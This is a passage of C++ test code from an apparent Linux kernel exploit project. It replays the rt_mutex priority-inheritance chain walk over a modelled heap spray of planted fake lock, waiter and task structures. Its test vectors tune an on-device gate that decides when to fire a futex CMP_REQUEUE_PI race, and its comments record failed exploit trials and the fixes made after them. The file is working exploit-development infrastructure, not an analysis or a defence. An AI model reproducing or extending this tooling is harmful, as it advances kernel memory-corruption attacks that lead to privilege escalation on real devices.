// pass6.9 (DIAGNOSIS14): walk-replay host tool. Replays the REAL
// rt_mutex_adjust_prio_chain over a memory model built from the gl-trace's
// planted pointers + HEXMAP page bytes + the kernel-image range.
//
//   S9 = the pass6.8 crash (page ours/healthy, walk dereferenced a planted
//        field that is not walk-safe).
//   S7 = a pass6.6 crash attempt (PLANT_RECYCLED lock_header class).
//
// H-A / H-B determination (see DIAGNOSIS14.md):
//   The lock header is the ONLY window covered by the S9 HEXMAP (buffer
//   0x2e80 -> kernel 0x2000: {wait_lock=0, root=node, leftmost=0, owner=0}).
//   The node (0x3a00), fake_task (0x400), fake_w0 (0x300) and stack-waiter
//   bytes are NOT in any HEXMAP window, so the sim loads them from the
//   route/deposit POINTER LINES - the forbidden trust (H-B). The sim also
//   historically used placeholder task offsets and skipped the wake
//   continuation (H-A). This tool loads the real bytes where they exist,
//   models the wake continuation at real task offsets, and proves the finding
//   by flipping node->prio so the requeue inserts leftmost -> [703] wake fires
//   -> wake_up_process(init_task) -> image-indexed task->pi_lock deref.
#include "attack/write_guard.hpp"
#include "race/walk_replay.hpp"

#include <cassert>
#include <cstdio>
#include <cstring>
#include <string>

using namespace ghostlock::walkreplay;

namespace {
    /* S9 planted graph (from the trace route/deposit/RTMXHDR lines). */
    constexpr std::uint64_t kPage = 0xffffff88e0630000ULL;
    constexpr std::uint64_t kIn0 = 0xffffff88e0630100ULL;
    constexpr std::uint64_t kFakeTask = 0xffffff88e0630400ULL;
    constexpr std::uint64_t kLock = 0xffffff88e0632000ULL;
    constexpr std::uint64_t kNode = 0xffffff88e0633a00ULL;
    constexpr std::uint64_t kInitTask = 0xffffff802a79be80ULL; /* IMAGE */
    constexpr std::uint64_t kOut0 = 0xffffff802aa42b90ULL;     /* IMAGE */
    constexpr std::uint64_t kImgBase = 0xffffff8028000000ULL;
    constexpr std::uint64_t kImgEnd = 0xffffff8038000000ULL;
    constexpr std::uint64_t kStackWaiter = 0xffffff87dd8cca00ULL;
    constexpr std::uint64_t kRealTask = 0xffffff87dd8c8000ULL;

    void put64(std::uint8_t *b, std::size_t off, std::uint64_t v) {
        std::memcpy(b + off, &v, 8);
    }

    /* Backing store for the spray page (caller-owned so Mem can point at it). */
    struct S9Store {
        std::uint8_t page[0x8000];
        std::uint8_t sw[0x60];
        std::uint8_t rt[0xB00];  /* large enough for pi_lock@0x9EC + pi_blocked_on@0xA18 */
        std::uint8_t img[16]; /* placeholder backing for the Image region */
        /* node->prio word - the ONE byte the finding turns on. Overridable so a
         * negative test can flip it. */
        S9Store() {
            std::memset(page, 0, sizeof(page));
            std::memset(sw, 0, sizeof(sw));
            std::memset(rt, 0, sizeof(rt));
            std::memset(img, 0, sizeof(img));
            build(0xFFFFFFFFu); /* sentinel prio: the pass6.7 layout */
        }
        void build(std::uint32_t node_prio) {
            /* lock header @ kernel 0x2000. Real HEXMAP bytes (buffer 0x2e80):
             * wait_lock=0, rb_root=node, rb_leftmost=0, owner=0. */
            put64(page, 0x2000 + kLockWaitLock, 0);
            put64(page, 0x2000 + kLockRoot, kNode);
            put64(page, 0x2000 + kLockLeftmost, 0);
            put64(page, 0x2000 + kLockOwner, 0);
            /* sentinel node @ kernel 0x3a00 (NOT in HEXMAP: from pointer lines). */
            put64(page, 0x3a00 + kWParentColor, 1);
            put64(page, 0x3a00 + kWRight, 0);
            put64(page, 0x3a00 + kWLeft, 0);
            put64(page, 0x3a00 + 0x18, kNode + 0x18);
            put64(page, 0x3a00 + kWTask, kInitTask);
            put64(page, 0x3a00 + kWLock, kLock);
            put64(page, 0x3a00 + kWPrio, node_prio);
            put64(page, 0x3a00 + kWDeadline, 0);
            /* the W1 relink node in0 @ kernel 0x100: children 0. */
            /* fake_task @ kernel 0x400: only usage/prio/pi_lock/pi_blocked_on
             * are planted by the planter - state and sched_class are NOT. */
            put64(page, 0x400 + 0x40, 0x100); /* usage */
            /* state (0x00) and sched_class (0x18) intentionally left 0 here
             * only to show the model; the real planter leaves them as canary. */
            /* deposited stack waiter (kernel stack). */
            put64(sw, kWParentColor, kIn0);
            put64(sw, kWRight, 0);
            put64(sw, kWLeft, kOut0);
            put64(sw, 0x18, kStackWaiter + 0x18);
            put64(sw, kWTask, kInitTask); /* ->task = init_task (IMAGE) */
            put64(sw, kWLock, kLock);
            put64(sw, kWPrio, 140);
            put64(sw, kWDeadline, 0);
            /* real trigger target. */
            put64(rt, kTPiBlockedOn, kStackWaiter);
            put64(rt, kTPrio, 121);
            put64(rt, kTDlDeadline, 0);
            put64(rt, kTPiLock, 0);
        }
    };

    void add_s9(Mem &m, S9Store &st) {
        m.add_region(kPage, kPage + 0x8000, Klass::Bytes, st.page, sizeof(st.page));
        m.add_region(kStackWaiter, kStackWaiter + 0x60, Klass::Bytes, st.sw, sizeof(st.sw));
        m.add_region(kRealTask, kRealTask + sizeof(st.rt), Klass::RealTask, st.rt, sizeof(st.rt));
        m.add_region(kImgBase, kImgEnd, Klass::Image, st.img, sizeof(st.img));
    }

    /* S7: pass6.6 recycled-header attempt - the lock header window is foreign. */
    struct S7Store {
        std::uint8_t page[0x8000];
        std::uint8_t sw[0x60];
        std::uint8_t rt[0xB00];
        std::uint8_t img[16];
        S7Store() {
            std::memset(page, 0, sizeof(page));
            std::memset(sw, 0, sizeof(sw));
            std::memset(rt, 0, sizeof(rt));
            std::memset(img, 0, sizeof(img));
            put64(sw, kTPiBlockedOn, kStackWaiter);
            put64(sw, kWLock, kLock);
            put64(rt, kTPiBlockedOn, kStackWaiter);
            put64(rt, kTPrio, 121);
            put64(rt, kTPiLock, 0);
        }
    };
    void add_s7(Mem &m, S7Store &st) {
        m.add_region(kPage, kPage + 0x8000, Klass::Bytes, st.page, sizeof(st.page));
        m.add_region(kLock, kLock + 0x20, Klass::Unknown, nullptr, 0); /* recycled */
        m.add_region(kStackWaiter, kStackWaiter + 0x60, Klass::Bytes, st.sw, sizeof(st.sw));
        m.add_region(kRealTask, kRealTask + sizeof(st.rt), Klass::RealTask, st.rt, sizeof(st.rt));
        m.add_region(kImgBase, kImgEnd, Klass::Image, st.img, sizeof(st.img));
    }

    /* Fill a Part-3 GateIn from the S9 planted graph. `node_prio` is the ONE
     * word the finding turns on: 0xFFFFFFFF (sentinel, pass6.7 layout) sorts the
     * waiter right -> SAFE; a value > waiter->prio (121) sorts it leftmost ->
     * [703] wake -> image-indexed crash. */
    GateIn fill_gate(std::uint32_t node_prio) {
        GateIn in{};
        in.task_va = kRealTask;
        in.stack_waiter_va = kStackWaiter;
        in.lock_va = kLock;
        in.node_va = kNode;
        in.in0_va = kIn0;
        in.img_base = kImgBase;
        in.img_end = kImgEnd;
        in.lock_wait_lock = 0;
        in.lock_root = kNode;
        in.lock_leftmost = 0;
        in.lock_owner = 0;
        in.node_pc = 1;
        in.node_right = 0;
        in.node_left = 0;
        in.node_task = kInitTask;
        in.node_lock = kLock;
        in.node_prio = node_prio;
        in.sw_pc = kIn0;
        in.sw_right = 0;
        in.sw_left = kOut0;
        in.sw_task = kInitTask;
        in.sw_lock = kLock;
        in.sw_prio = 140;
        in.task_prio = 121;
        /* pass8 (DIAGNOSIS20): the owned extent - the S9 page image itself
         * ([kPage, kPage+0x8000)); every planted VA of this graph (kLock,
         * kNode, kIn0, kFakeTask) lands inside it, matching the device glue's
         * heap.current.base + attack::kPayloadChunkSize injection. */
        in.owned_lo = kPage;
        in.owned_hi = kPage + 0x8000;
        return in;
    }

    void dump(const Verdict &v, const Mem &m) {
        std::printf("  verdict=%s nsteps=%zu\n", v.safe ? "SAFE" : "UNSAFE", m.nsteps);
        if (!v.safe) {
            std::printf("  FINDING field=%s va=%016llx val=%016llx why=%s src=%s\n",
                        v.field ? v.field : "?", (unsigned long long) v.va,
                        (unsigned long long) v.val, v.why ? v.why : "?",
                        v.src ? v.src : "?");
        }
        for (std::size_t i = 0; i < m.nsteps; i++) {
            const Step &s = m.steps[i];
            std::printf("    %-28s %-16s va=%016llx val=%016llx %s\n",
                        s.field ? s.field : "?", s.src ? s.src : "?",
                        (unsigned long long) s.va, (unsigned long long) s.val,
                        s.status ? s.status : "?");
        }
    }
} // namespace

int main() {
    // ---- S9: the pass6.8 crash replay (as-captured bytes) ----
    Verdict s9;
    {
        S9Store st;
        Mem m;
        add_s9(m, st);
        s9 = replay(m, kRealTask, kRealTask);
        std::printf("S9 replay (as captured): %s\n", s9.safe ? "SAFE" : "UNSAFE");
        dump(s9, m);
    }

    std::printf("\n");

    // ---- S7: the pass6.6 recycled-header replay ----
    {
        S7Store st;
        Mem m;
        add_s7(m, st);
        Verdict v = replay(m, kRealTask, kRealTask);
        std::printf("S7 replay (recycled header): %s\n", v.safe ? "SAFE" : "UNSAFE");
        dump(v, m);
    }

    std::printf("\n");

    // ---- (h) the S9 crash reproduction: flip node->prio so the requeue
    //      inserts LEFTMOST -> [703] wake fires -> wake_up_process(init_task)
    //      -> image-indexed task->pi_lock. This is THE finding. ----
    {
        S9Store st;
        st.build(200); /* node->prio = 200 > waiter->prio 121 => left insert */
        Mem m;
        add_s9(m, st);
        Verdict v = replay(m, kRealTask, kRealTask);
        std::printf("S9 crash-repro (node.prio=200): %s\n", v.safe ? "SAFE" : "UNSAFE");
        dump(v, m);
        assert(!v.safe);
        /* THE finding: the [704] wake fires wake_up_process(init_task) -> the
         * image-indexed sched_class->enqueue_task deref. Pin the exact field. */
        assert(v.field != nullptr);
        assert(std::strcmp(v.field, "sched_class->enqueue_task") == 0);
        assert(std::strcmp(v.why, "image-indexed") == 0);
    }

    // ---- negative test: flip a field that IS on the read path ----
    {
        S9Store st;
        Mem m;
        add_s9(m, st);
        /* node.rb_right (0x3a08) is read by the enqueue descent (goes RIGHT).
         * Flip it to a user pointer -> the descent follows it -> unsafe:user. */
        for (std::size_t i = 0; i < m.nregions; i++) {
            if (m.regions[i].lo == kPage) {
                std::uint64_t bad = 0x00000059c15ea160ULL;
                std::memcpy(const_cast<std::uint8_t *>(m.regions[i].bytes) +
                                    0x3a00 + kWRight,
                            &bad, 8);
            }
        }
        Verdict v = replay(m, kRealTask, kRealTask);
        std::printf("\nnegative (corrupt node.rb_right=user): %s\n",
                    v.safe ? "SAFE (BAD)" : "UNSAFE (ok)");
        assert(!v.safe);
    }

    // ---- Part 3: the on-device pre-fire gate (walk_gate) ---------------
    // The gate runs the SAME replay over the deposit words with NO step buffer
    // and NO heap. Sentinel layout must gate SAFE (fire); the leftmost-insert
    // layout must gate UNSAFE at the wake deref (abort, do not fire).
    {
        Verdict gsafe = walk_gate(fill_gate(0xFFFFFFFFu));
        std::printf("\ngate (node.prio=sentinel): %s\n",
                    gsafe.safe ? "SAFE (fire)" : "UNSAFE (abort)");
        assert(gsafe.safe);

        Verdict gbad = walk_gate(fill_gate(200));
        std::printf("gate (node.prio=200): %s\n",
                    gbad.safe ? "SAFE (BAD)" : "UNSAFE (abort, ok)");
        assert(!gbad.safe);
        assert(std::strcmp(gbad.field, "sched_class->enqueue_task") == 0);
        std::printf("  abort reason = walk-replay-unsafe:%s\n", gbad.field);
    }

    // ---- pass7.0 (DIAGNOSIS15): the PRE-REQUEUE gate vectors -----------
    // The device gate (PiRace::run, threads.cpp) reads the node-page view
    // BEFORE CMP_REQUEUE_PI and vetoes the arm when the replay is not safe or
    // the node prio word is no longer the planted sentinel. These vectors pin
    // both verdicts over a predeposit-shaped page image - the node prio word
    // is written into the page bytes and read back BY OFFSET, the same
    // extraction the device rd lambda performs over skb_buffer - and count
    // every walk_gate seam invocation, so a refactor that stops calling the
    // gate (or flips a verdict) fails here.
    {
        std::size_t gate_calls = 0;
        const auto counted_gate = [&gate_calls](const GateIn &in) {
            gate_calls++;
            return walk_gate(in);
        };
        /* (a) HOT predeposit slot: the page image carries a recycled real
         * node - prio 200 where the plant expects the sentinel. Read the word
         * back by offset -> leftmost insert -> [703] wake -> the image-indexed
         * enqueue_task deref. UNSAFE => the arm is vetoed before the requeue. */
        {
            S9Store st;
            st.build(200);
            std::uint64_t word = 0;
            std::memcpy(&word, st.page + (kNode - kPage) + kWPrio, 8);
            GateIn in = fill_gate(0);
            in.node_prio = word;
            Verdict v = counted_gate(in);
            std::printf("\npredeposit gate (hot node prio=200): %s\n",
                        v.safe ? "SAFE (BAD)" : "UNSAFE (veto, ok)");
            assert(!v.safe);
            assert(std::strcmp(v.field, "sched_class->enqueue_task") == 0);
            /* pass7.1: the hot word is vetoed by the baseline rule (neither
             * the template prio nor the sentinel - see the pass7.1 section
             * below); the replay finding stays pinned here. */
            assert(static_cast<std::uint32_t>(in.node_prio) != 0xFFFFFFFFu);
        }
        /* (b) EMPTY predeposit slot: every word the planter stamps - the
         * sentinel prio keeps the requeue RIGHT, rb_leftmost stays 0, no wake
         * -> SAFE, the arm proceeds to CMP_REQUEUE_PI. */
        {
            S9Store st; /* ctor builds the sentinel plant */
            std::uint64_t word = 0;
            std::memcpy(&word, st.page + (kNode - kPage) + kWPrio, 8);
            GateIn in = fill_gate(0);
            in.node_prio = word;
            Verdict v = counted_gate(in);
            std::printf("predeposit gate (all-sentinel/empty): %s\n",
                        v.safe ? "SAFE (arm, ok)" : "UNSAFE (BAD)");
            assert(v.safe);
            assert(word == 0xFFFFFFFFull);
        }
        /* (c) the gate seam ran exactly once per vector. */
        assert(gate_calls == 2);
        std::printf("gate seam calls = %zu\n", gate_calls);
    }

    // ---- pass7.1 (DIAGNOSIS16): the pre-deposit baseline-vs-hot rule -----
    // Trial 70: the pass7.0 sentinel clause vetoed EVERY arm because the
    // pre-deposit fallback identity (legacy W0) carries the spray template's
    // deterministic prio stamp (kernel::FAKE_WAITER_PRIO = 140), not the
    // deposited sentinel - the contract was unsatisfiable at that site and
    // stalled the exploit (0 SAFE / 14 UNSAFE, constant 0x8c). These vectors
    // pin the replacement rule over the SAME offset-readback extraction +
    // counting seam: baseline word => proceed, hot word => veto, sentinel =>
    // proceed, and a baseline word does NOT disarm the replay for any OTHER
    // finding. Device trigger model: task_prio = 120 + PSELECT_CONSUMER_NICE.
    {
        constexpr std::int32_t kDeviceTaskPrio =
                139; /* 120 + kernel::PSELECT_CONSUMER_NICE (threads.cpp gate) */
        std::size_t gate_calls = 0;
        const auto counted_gate = [&gate_calls](const GateIn &in) {
            gate_calls++;
            return walk_gate(in);
        };
        /* (d) BASELINE word: the spray builder's W0 stamp (140). The replay
         * ALONE still rejects it - trigger prio 139 < 140 sorts the requeue
         * LEFT -> leftmost insert -> the modeled wake continuation reports
         * sched_class->enqueue_task image-indexed - and that is exactly why
         * the rule exists: on the live trigger task the wake is the ordinary
         * PI propagation wake, so the exact signature is downgraded and the
         * arm proceeds. (pass7.2/DIAGNOSIS17: the downgrade generalized from
         * this single signature to the whole WalkPhase::WakeContinuation
         * closure - this vector's finding stays inside it.) */
        {
            S9Store st;
            st.build(static_cast<std::uint32_t>(kPredepositTemplatePrio));
            std::uint64_t word = 0;
            std::memcpy(&word, st.page + (kNode - kPage) + kWPrio, 8);
            assert(word == kPredepositTemplatePrio);
            GateIn in = fill_gate(0);
            in.node_prio = word;
            in.task_prio = kDeviceTaskPrio;
            Verdict v = counted_gate(in);
            std::printf("\npredeposit rule (baseline prio=%llu): replay=%s "
                        "field=%s -> %s\n",
                        (unsigned long long) word,
                        v.safe ? "SAFE" : "UNSAFE",
                        v.field ? v.field : "-",
                        predeposit_prio_veto(v, word) ? "VETO (BAD)"
                                                      : "proceed (ok)");
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "sched_class->enqueue_task") == 0);
            assert(v.why != nullptr && std::strcmp(v.why, "image-indexed") == 0);
            assert(predeposit_prio_baseline(word));
            assert(!predeposit_prio_veto(v, word)); /* baseline => proceed */
        }
        /* (e) HOT word: a recycled real node (prio 200, the gl68/69 S9
         * value). Neither baseline nor sentinel => veto; the S9-class power
         * is kept. */
        {
            S9Store st;
            st.build(200);
            std::uint64_t word = 0;
            std::memcpy(&word, st.page + (kNode - kPage) + kWPrio, 8);
            GateIn in = fill_gate(0);
            in.node_prio = word;
            in.task_prio = kDeviceTaskPrio;
            Verdict v = counted_gate(in);
            std::printf("predeposit rule (hot prio=%llu): replay=%s -> %s\n",
                        (unsigned long long) word,
                        v.safe ? "SAFE (BAD)" : "UNSAFE (ok)",
                        predeposit_prio_veto(v, word) ? "VETO (ok)"
                                                      : "proceed (BAD)");
            assert(!predeposit_prio_baseline(word));
            assert(predeposit_prio_veto(v, word)); /* hot => veto */
        }
        /* (f) SENTINEL word: the deposited-slot contract. Right insert ->
         * leftmost stays 0 -> no wake: the replay is SAFE and the rule
         * proceeds (the pass7.0 vector (b) verdict, re-pinned at the device
         * trigger prio). */
        {
            S9Store st; /* ctor builds the sentinel plant */
            std::uint64_t word = 0;
            std::memcpy(&word, st.page + (kNode - kPage) + kWPrio, 8);
            assert(word == 0xFFFFFFFFull);
            GateIn in = fill_gate(0);
            in.node_prio = word;
            in.task_prio = kDeviceTaskPrio;
            Verdict v = counted_gate(in);
            std::printf("predeposit rule (sentinel): replay=%s -> %s\n",
                        v.safe ? "SAFE (ok)" : "UNSAFE (BAD)",
                        predeposit_prio_veto(v, word) ? "VETO (BAD)"
                                                      : "proceed (ok)");
            assert(v.safe);
            assert(predeposit_prio_baseline(word));
            assert(!predeposit_prio_veto(v, word));
        }
        /* (g) A baseline word does NOT disarm the replay: same page, but the
         * lock root points into the USER range -> the enqueue descent faults
         * at entry->prio BEFORE any prio sort can matter. The veto keeps the
         * replay's field: layout findings stand next to the baseline rule. */
        {
            S9Store st;
            st.build(static_cast<std::uint32_t>(kPredepositTemplatePrio));
            std::uint64_t word = 0;
            std::memcpy(&word, st.page + (kNode - kPage) + kWPrio, 8);
            GateIn in = fill_gate(0);
            in.node_prio = word;
            in.task_prio = kDeviceTaskPrio;
            in.lock_root = 0x00000059c15ea160ULL; /* user-range pointer */
            Verdict v = counted_gate(in);
            std::printf("predeposit rule (baseline + foreign lock root): "
                        "replay=%s field=%s -> %s\n",
                        v.safe ? "SAFE (BAD)" : "UNSAFE (ok)",
                        v.field ? v.field : "?",
                        predeposit_prio_veto(v, word) ? "VETO (ok)"
                                                      : "proceed (BAD)");
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "entry->prio") == 0);
            assert(predeposit_prio_veto(v, word)); /* other finding stands */
        }
        /* (h) the gate seam ran exactly once per vector. */
        assert(gate_calls == 4);
        std::printf("gate seam calls = %zu\n", gate_calls);
    }

    // ---- pass7.2 (DIAGNOSIS17): device-shape wake-load regression ----------
    // Trial 71 (pass7.1 head e872ed92): the prio rule passed (node_prio=0x8c
    // baseline on every arm) but 12/12 arms STILL vetoed at
    // field=wake_task->pi_lock. Root cause: the whitelist was built from the
    // HOST-modeled signature - fill_gate parks the wake target (init_task)
    // inside the WIDE image window, so the wake walk completes all three loads
    // and dies at the image-indexed sched_class->enqueue_task deref. On the
    // DEVICE the template carries REAL kernel-range task pointers, so the wake
    // walk dies at a LOAD (wake_task->pi_lock, why=unknown) - a different
    // field+why the single-signature whitelist does not cover. pass7.2 tags
    // the wake continuation as a PATH (WalkPhase::WakeContinuation) and
    // downgrades the whole closure on a baseline word. These vectors pin the
    // device shape end-to-end through walk_gate plus the full closure at the
    // decision layer.
    {
        constexpr std::int32_t kDeviceTaskPrio =
                139; /* 120 + kernel::PSELECT_CONSUMER_NICE (threads.cpp gate) */
        std::size_t gate_calls = 0;
        const auto counted_gate = [&gate_calls](const GateIn &in) {
            gate_calls++;
            return walk_gate(in);
        };
        /* Device-shape GateIn factory: baseline-capable prio word + the wake
         * target parked at the base of a NARROW image window covering +0x00
         * (state) ONLY. The state load succeeds as an image load; the NEXT
         * wake load (pi_lock at +0x9EC) falls outside every region -> a kernel
         * -range load failure: field=wake_task->pi_lock, why=unknown - the
         * exact trial-71 signature. sw_left=0 keeps the rb_erase leaf layout
         * off the narrowed window (its case-2 target kOut0 lives in the image
         * range under the default fill_gate layout). */
        const auto device_shape = [](std::uint64_t prio) {
            GateIn in = fill_gate(0);
            in.node_prio = prio;
            in.task_prio = kDeviceTaskPrio;
            in.sw_task = kInitTask;     /* template-carried wake target */
            in.sw_left = 0;             /* leaf: erase stays off the window */
            in.img_base = kInitTask;    /* narrow window: covers +0x00 only */
            in.img_end = kInitTask + 8;
            return in;
        };
        /* (i) BASELINE word + device-shape wake load failure: the replay is
         * UNSAFE at wake_task->pi_lock (tagged WakeContinuation, why=unknown).
         * pass7.2 PROCEEDED here - the trial-71 stall fix. pass11 (DIAGNOSIS23)
         * SUPERSEDES the pass-through for UNNAMED findings: trial 76's fired
         * attempt went through exactly this hole and died inside the syscall,
         * so why=unknown now VETOS (skip is cheap; the stamp carries the
         * unrecognized word - U-series below). The trial-71 stall lesson
         * survives for NAMED whys: vectors (d)/(iii)/U2 keep image-indexed and
         * user proceeding on baseline words. */
        {
            GateIn in = device_shape(kPredepositTemplatePrio);
            Verdict v = counted_gate(in);
            std::printf("\npredeposit rule (device-shape baseline): "
                        "replay=%s field=%s why=%s phase=%s -> %s\n",
                        v.safe ? "SAFE" : "UNSAFE",
                        v.field ? v.field : "-",
                        v.why ? v.why : "-",
                        v.phase == WalkPhase::WakeContinuation ? "wake" : "main",
                        predeposit_prio_veto(v, in.node_prio) ? "VETO (ok)"
                                                              : "proceed (BAD)");
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "wake_task->pi_lock") == 0);
            assert(v.why != nullptr && std::strcmp(v.why, "unknown") == 0);
            assert(v.phase == WalkPhase::WakeContinuation);
            assert(predeposit_prio_baseline(in.node_prio));
            assert(predeposit_prio_veto(v, in.node_prio)); /* pass11: unnamed stands */
            assert(predeposit_unknown_veto(v, in.node_prio)); /* stamp form */
            assert(unknown_stamp_word(v) == v.va && v.val == 0); /* load-miss */
        }
        /* (ii) Same device shape, HOT word (200): the closure must NOT rescue a
         * hot node - veto regardless of the (still unsafe) replay verdict. */
        {
            GateIn in = device_shape(200);
            Verdict v = counted_gate(in);
            std::printf("predeposit rule (device-shape hot): replay=%s "
                        "-> %s\n",
                        v.safe ? "SAFE (BAD)" : "UNSAFE (ok)",
                        predeposit_prio_veto(v, in.node_prio) ? "VETO (ok)"
                                                              : "proceed (BAD)");
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "wake_task->pi_lock") == 0);
            assert(!predeposit_prio_baseline(in.node_prio));
            assert(predeposit_prio_veto(v, in.node_prio)); /* hot => veto */
        }
        /* (iii) Decision-layer closure matrix, pass11-refined: EVERY wake-
         * continuation field proceeds on BOTH baseline words for NAMED whys
         * (image-indexed/user - the recognized planted shapes; trials-70/71/72
         * stall safety) and vetoes on a hot word regardless; UNNAMED whys
         * (unknown - and any unrecognized/future/null token) veto even on
         * baseline words (the trial-76 fired-attempt class); non-wake findings
         * - including the near-miss task->pi_lock and the top_waiter->task hop
         * that selects the wake target - stand even on a baseline word. Pins
         * the WHOLE closure, not one member, and the why-dependence pass11
         * introduced. */
        {
            const char *wake_fields[] = {"wake_task->state", "wake_task->pi_lock",
                                         "wake_task->sched_class",
                                         "sched_class->enqueue_task"};
            const char *whys[] = {"unknown", "image-indexed", "user"};
            const char *main_fields[] = {"entry->prio", "task->pi_lock",
                                         "top_waiter->task",
                                         "lock->waiters.rb_node"};
            std::size_t cases = 0;
            for (const char *f : wake_fields)
                for (const char *w : whys) {
                    Verdict v{};
                    v.safe = false;
                    v.field = f;
                    v.why = w;
                    v.phase = WalkPhase::WakeContinuation;
                    if (walk_finding_named(w)) {
                        /* NAMED: the pass7.2 downgrade survives. */
                        assert(!predeposit_prio_veto(v, kPredepositTemplatePrio));
                        assert(!predeposit_prio_veto(v, 0xFFFFFFFFull));
                    } else {
                        /* pass11: UNNAMED vetoes on BOTH baseline words. */
                        assert(predeposit_prio_veto(v, kPredepositTemplatePrio));
                        assert(predeposit_prio_veto(v, 0xFFFFFFFFull));
                        assert(predeposit_unknown_veto(v, kPredepositTemplatePrio));
                        assert(predeposit_unknown_veto(v, 0xFFFFFFFFull));
                    }
                    assert(predeposit_prio_veto(v, 200)); /* hot always vetoes */
                    cases += 3;
                }
            for (const char *f : main_fields) {
                Verdict v{};
                v.safe = false;
                v.field = f;
                v.why = "unknown";
                v.phase = WalkPhase::Main;
                assert(predeposit_prio_veto(v, kPredepositTemplatePrio));
                assert(predeposit_prio_veto(v, 0xFFFFFFFFull));
                cases += 2;
            }
            /* pass11: an unrecognized FUTURE token and a null why are unnamed
             * too - the fail-closed default (never proceed on a word the gate
             * cannot name). */
            {
                Verdict fv{};
                fv.safe = false;
                fv.field = "wake_task->pi_lock";
                fv.why = "future-token";
                fv.phase = WalkPhase::WakeContinuation;
                assert(predeposit_prio_veto(fv, kPredepositTemplatePrio));
                assert(predeposit_unknown_veto(fv, kPredepositTemplatePrio));
                Verdict nv{};
                nv.safe = false;
                nv.field = "wake_task->pi_lock";
                nv.why = nullptr;
                nv.phase = WalkPhase::WakeContinuation;
                assert(predeposit_prio_veto(nv, kPredepositTemplatePrio));
                assert(predeposit_unknown_veto(nv, kPredepositTemplatePrio));
                cases += 2;
            }
            Verdict clean{}; /* safe verdict: baseline proceeds */
            assert(!predeposit_prio_veto(clean, kPredepositTemplatePrio));
            std::printf("closure matrix cases = %zu\n", cases);
        }
        /* (iv) the gate seam ran once per end-to-end vector. */
        assert(gate_calls == 2);
        std::printf("gate seam calls = %zu\n", gate_calls);
    }

    // ---- pass7.4 (DIAGNOSIS19 §5): [7] requeue-tree coherence vectors ------
    // Trial 72's WALKGATE armed the LEGACY pair (fake_lock/fake_w0) because
    // race->armed_* are stored only at the END of build_fdsets - its SAFE
    // verdict covered geometry the mode=slot walk never reads, and nothing in
    // the replay checked that the lock header's rb_root points at the node
    // planted for the armed slot. The load-only model cannot see that class: a
    // root pointing at ANOTHER readable sprayed region replays clean while the
    // kernel's [663]/[684] dequeue/enqueue descends through bytes that are not
    // our plant. requeue_coherence + the walk_gate upgrade make the mismatch a
    // replay finding pre-device; these vectors pin both required regressions.
    {
        /* (A0) the pure helper: exact identity => coherent; any other root =>
         * mismatch; a zero/unknown stamped identity is NEVER coherent. */
        assert(requeue_coherence(kNode, kNode).coherent);
        assert(!requeue_coherence(kNode + ghostlock::attack::kRtMutexNodeStride, kNode).coherent);
        assert(requeue_coherence(kNode + ghostlock::attack::kRtMutexNodeStride,
                                 kNode).why != nullptr &&
               std::strcmp(requeue_coherence(kNode + ghostlock::attack::kRtMutexNodeStride,
                                             kNode).why,
                           "header-node-mismatch") == 0);
        assert(!requeue_coherence(kNode, 0).coherent /* fail closed */);

        std::size_t gate_calls = 0;
        const auto counted_gate = [&gate_calls](const GateIn &in) {
            gate_calls++;
            return walk_gate(in);
        };

        /* (A1) MISMATCH inside a modeled window: root -> node+0x08 (still
         * inside the planted-node byte window walk_gate models). Every load
         * resolves, the plain replay would come back SAFE - the guard must
         * flip it. Main phase => the veto stands on BOTH baseline words
         * (trial-70/71 lesson: a non-wake finding is never downgraded). */
        {
            GateIn in = fill_gate(0);
            in.node_prio = kPredepositTemplatePrio;
            in.task_prio = 139; /* device trigger prio */
            in.lock_root = kNode + 0x08; /* != stamped node, modeled window */
            Verdict v = counted_gate(in);
            std::printf("\ncoherence (root=node+8): replay=%s "
                        "field=%s why=%s -> %s\n",
                        v.safe ? "SAFE (BAD)" : "UNSAFE (ok)",
                        v.field ? v.field : "-",
                        v.why ? v.why : "-",
                        predeposit_prio_veto(v, in.node_prio) ? "VETO (ok)"
                                                              : "proceed (BAD)");
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "lock->waiters.rb_node") == 0);
            assert(v.src != nullptr && std::strcmp(v.src, "rtmutex.c:684") == 0);
            assert(v.why != nullptr &&
                   std::strcmp(v.why, "header-node-mismatch") == 0);
            assert(v.phase == WalkPhase::Main);
            assert(v.va == in.lock_root && v.val == kNode);
            assert(predeposit_prio_baseline(in.node_prio));
            assert(predeposit_prio_veto(v, in.node_prio)); /* stands */
            assert(predeposit_prio_veto(v, 0xFFFFFFFFull)); /* sentinel too */
        }

        /* (B1) COHERENT stamped node + Image-provenance wake task: the walk
         * runs the FULL depth through [9] - owner==0 clean exit, leftmost
         * insert, the rtmutex.c:703-704 wake fires on the deposit-residue
         * stack waiter whose task word is init_task (Image). The only finding
         * stays inside the WakeContinuation closure, so the gate rule PROCEEDS
         * ("safe through [9]" at the decision layer) - the pass7.2 downgrade
         * contract, re-pinned under the coherence regime. */
        {
            GateIn in = fill_gate(0);
            in.node_prio = kPredepositTemplatePrio;
            in.task_prio = 139; /* 139 < 140 => LEFT insert => wake fires */
            assert(requeue_coherence(in.lock_root, in.node_va).coherent);
            Verdict v = counted_gate(in);
            std::printf("coherence (stamped node + image task): "
                        "replay=%s field=%s phase=%s -> %s\n",
                        v.safe ? "SAFE" : "UNSAFE",
                        v.field ? v.field : "-",
                        v.phase == WalkPhase::WakeContinuation ? "wake"
                                                               : "main",
                        predeposit_prio_veto(v, in.node_prio) ? "VETO (BAD)"
                                                              : "proceed (ok)");
            /* Reached the wake depth: whatever the closure reports, it is NOT
             * a Main-phase finding - [9]'s clean-exit branch ran to completion. */
            assert(v.phase == WalkPhase::WakeContinuation);
            assert(predeposit_prio_baseline(in.node_prio));
            assert(!predeposit_prio_veto(v, in.node_prio)); /* proceed */
        }

        /* (B2) COHERENT + sentinel word: the requeue sorts RIGHT, leftmost
         * stays 0, no wake - fully SAFE, unchanged by the coherence guard
         * (the pass7.0 contract re-pinned at the device trigger prio). */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 0xFFFFFFFFu;
            in.task_prio = 139;
            Verdict v = counted_gate(in);
            std::printf("coherence (sentinel): %s\n",
